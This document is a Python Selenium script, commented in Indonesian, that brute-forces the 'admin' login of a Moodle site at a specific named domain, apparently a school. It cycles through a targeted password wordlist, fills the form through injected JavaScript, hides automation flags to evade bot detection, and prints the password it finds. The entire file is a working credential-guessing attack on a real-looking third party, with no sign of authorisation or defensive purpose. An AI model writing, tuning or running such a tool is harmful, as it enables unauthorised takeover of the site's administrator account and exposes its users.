#!/usr/bin/env python3
"""
Moodle Admin Brute-Force Tool - SELENIUM TURBO EDITION
Target: https://smadapas.biz.id/xii-adminnya./login/index.php

OPTIMASI KECEPATAN:
  - Input via JavaScript (bukan send_keys) → instan, tanpa delay ketik
  - Tidak reload halaman setiap percobaan → clear & isi ulang di tempat
  - Tidak ada time.sleep tetap → pakai WebDriverWait presisi
  - Deteksi error/sukses via JS langsung dari DOM
"""

import sys
import os
import time
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import TimeoutException, WebDriverException

# ===================== KONFIGURASI =====================
TARGET_URL = "https://smadapas.biz.id/xii-adminnya./login/index.php"
USERNAME   = "admin"
WORDLIST   = "passwords_targeted.txt"
HEADLESS   = False   # True = background (lebih cepat), False = tampil browser

# Timeout tunggu respons server setelah klik login (detik)
# Turunkan jika server cepat, naikkan jika koneksi lambat
RESPONSE_TIMEOUT = 6

# Delay antar percobaan (detik). 0 = secepat mungkin.
# Naikkan ke 1-2 jika kena rate-limit / captcha
DELAY_BETWEEN = 0
# =======================================================


# ── JS helpers ────────────────────────────────────────────
JS_SET_VALUE = """
    var el = document.getElementById(arguments[0]);
    var nativeInputValueSetter = Object.getOwnPropertyDescriptor(
        window.HTMLInputElement.prototype, 'value').set;
    nativeInputValueSetter.call(el, arguments[1]);
    el.dispatchEvent(new Event('input', { bubbles: true }));
    el.dispatchEvent(new Event('change', { bubbles: true }));
"""

JS_CLICK = "document.getElementById(arguments[0]).click();"

JS_CHECK_ERROR = """
    var el = document.querySelector(
        '#loginerrormessage, .loginerrors, [data-region="loginerrors"]'
    );
    return el ? el.innerText.trim() : '';
"""

JS_CHECK_INPUT_READY = """
    var u = document.getElementById('username');
    var p = document.getElementById('password');
    var b = document.getElementById('loginbtn');
    return !!(u && p && b);
"""


def load_wordlist(path: str) -> list:
    if not os.path.isfile(path):
        print(f"[!] File tidak ditemukan: {path}")
        sys.exit(1)
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        passwords = [line.strip() for line in f if line.strip()]
    print(f"[+] Loaded {len(passwords)} passwords dari '{path}'")
    return passwords


def build_driver(headless: bool) -> webdriver.Chrome:
    options = Options()
    if headless:
        options.add_argument("--headless=new")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_argument("--disable-extensions")
    options.add_argument("--disable-gpu")
    options.add_argument("--dns-prefetch-disable")
    options.add_experimental_option("excludeSwitches", ["enable-automation"])
    options.add_experimental_option("useAutomationExtension", False)

    # Matikan gambar → halaman lebih ringan, loading lebih cepat
    prefs = {"profile.managed_default_content_settings.images": 2}
    options.add_experimental_option("prefs", prefs)

    try:
        from webdriver_manager.chrome import ChromeDriverManager
        driver = webdriver.Chrome(
            service=Service(ChromeDriverManager().install()),
            options=options
        )
    except Exception:
        driver = webdriver.Chrome(options=options)

    # Sembunyikan flag webdriver dari JS
    driver.execute_cdp_cmd(
        "Page.addScriptToEvaluateOnNewDocument",
        {"source": "Object.defineProperty(navigator,'webdriver',{get:()=>undefined})"}
    )
    # Hapus timeout implisit bawaan Selenium (kita atur sendiri)
    driver.implicitly_wait(0)
    return driver


def fill_and_submit(driver: webdriver.Chrome, username: str, password: str) -> None:
    """Isi form login via JS lalu klik submit — INSTAN."""
    driver.execute_script(JS_SET_VALUE, "username", username)
    driver.execute_script(JS_SET_VALUE, "password", password)
    driver.execute_script(JS_CLICK, "loginbtn")


def wait_for_response(driver: webdriver.Chrome, timeout: int) -> str:
    """
    Tunggu hingga:
      - URL berubah (redirect → kemungkinan sukses), atau
      - Muncul elemen error di DOM
    Return: 'success' | 'failed' | 'timeout'
    """
    start = time.time()
    login_url_fragment = "login/index.php"

    while time.time() - start < timeout:
        # Cek error dulu (lebih sering muncul duluan)
        try:
            err_text = driver.execute_script(JS_CHECK_ERROR)
            if err_text:
                return "failed"
        except Exception:
            pass

        # Cek URL sudah redirect
        try:
            current = driver.current_url.lower()
            if login_url_fragment not in current:
                return "success"
        except Exception:
            pass

        time.sleep(0.05)   # polling interval 50ms → sangat responsif

    return "timeout"


def is_on_login_page(driver: webdriver.Chrome) -> bool:
    """Cek apakah browser masih di halaman login dan form siap diisi."""
    try:
        return driver.execute_script(JS_CHECK_INPUT_READY)
    except Exception:
        return False


def main():
    print("""
    ╔═══════════════════════════════════════════════════╗
    ║   Moodle Brute-Force — SELENIUM TURBO EDITION     ║
    ║   Target : smadapas.biz.id                        ║
    ║   Mode   : JavaScript Injection (NO send_keys)    ║
    ╚═══════════════════════════════════════════════════╝
    """)

    wordlist_path = sys.argv[1] if len(sys.argv) > 1 else WORDLIST
    username      = sys.argv[2] if len(sys.argv) > 2 else USERNAME

    passwords = load_wordlist(wordlist_path)
    total     = len(passwords)

    print(f"[*] Target   : {TARGET_URL}")
    print(f"[*] Username : {username}")
    print(f"[*] Wordlist : {wordlist_path} ({total} passwords)")
    print(f"[*] Headless : {HEADLESS}")
    print(f"[*] Delay    : {DELAY_BETWEEN}s  |  Timeout respons: {RESPONSE_TIMEOUT}s\n")

    driver = build_driver(HEADLESS)
    found  = None

    try:
        # Buka halaman login SEKALI di awal
        print("[*] Membuka halaman login...")
        driver.get(TARGET_URL)

        # Tunggu form siap
        WebDriverWait(driver, 15).until(
            lambda d: d.execute_script(JS_CHECK_INPUT_READY)
        )
        print("[+] Halaman login siap. Memulai brute-force...\n")

        for i, password in enumerate(passwords, start=1):
            # ── Pastikan masih di halaman login ──────────────────
            if not is_on_login_page(driver):
                # Mungkin error / redirect aneh → kembali ke login
                driver.get(TARGET_URL)
                try:
                    WebDriverWait(driver, 10).until(
                        lambda d: d.execute_script(JS_CHECK_INPUT_READY)
                    )
                except TimeoutException:
                    print(f"[!] Gagal kembali ke halaman login. Stop.")
                    break

            # ── Progress ─────────────────────────────────────────
            sys.stdout.write(f"\r[*] [{i:>5}/{total}] Mencoba: {password:<45}")
            sys.stdout.flush()

            # ── Isi & submit via JS ───────────────────────────────
            fill_and_submit(driver, username, password)

            # ── Tunggu respons server ─────────────────────────────
            result = wait_for_response(driver, RESPONSE_TIMEOUT)

            if result == "success":
                print(f"\n\n{'='*62}")
                print(f"[***] LOGIN SUKSES!")
                print(f"[***] Username : {username}")
                print(f"[***] Password : {password}")
                print(f"[***] URL      : {driver.current_url}")
                print(f"{'='*62}\n")
                found = password
                break

            elif result == "timeout":
                print(f"\n[!] [{i}/{total}] TIMEOUT ({RESPONSE_TIMEOUT}s) — {password}")
                # Reload halaman login dan lanjut
                driver.get(TARGET_URL)
                WebDriverWait(driver, 10).until(
                    lambda d: d.execute_script(JS_CHECK_INPUT_READY)
                )

            # result == "failed" → lanjut, halaman login masih terbuka

            if DELAY_BETWEEN > 0:
                time.sleep(DELAY_BETWEEN)

    except KeyboardInterrupt:
        print("\n\n[!] Dihentikan oleh user (Ctrl+C).")

    except WebDriverException as e:
        print(f"\n[!] WebDriver error: {e}")

    finally:
        print()
        if found:
            print(f"[✔] PASSWORD DITEMUKAN : {found}")
            print("[✔] Browser masih terbuka. Catat passwordnya!")
            input("Tekan Enter untuk menutup browser...")
        else:
            if found is None:
                print(f"[-] Selesai. Semua {total} password sudah dicoba — tidak ada yang cocok.")

        driver.quit()


if __name__ == "__main__":
    main()
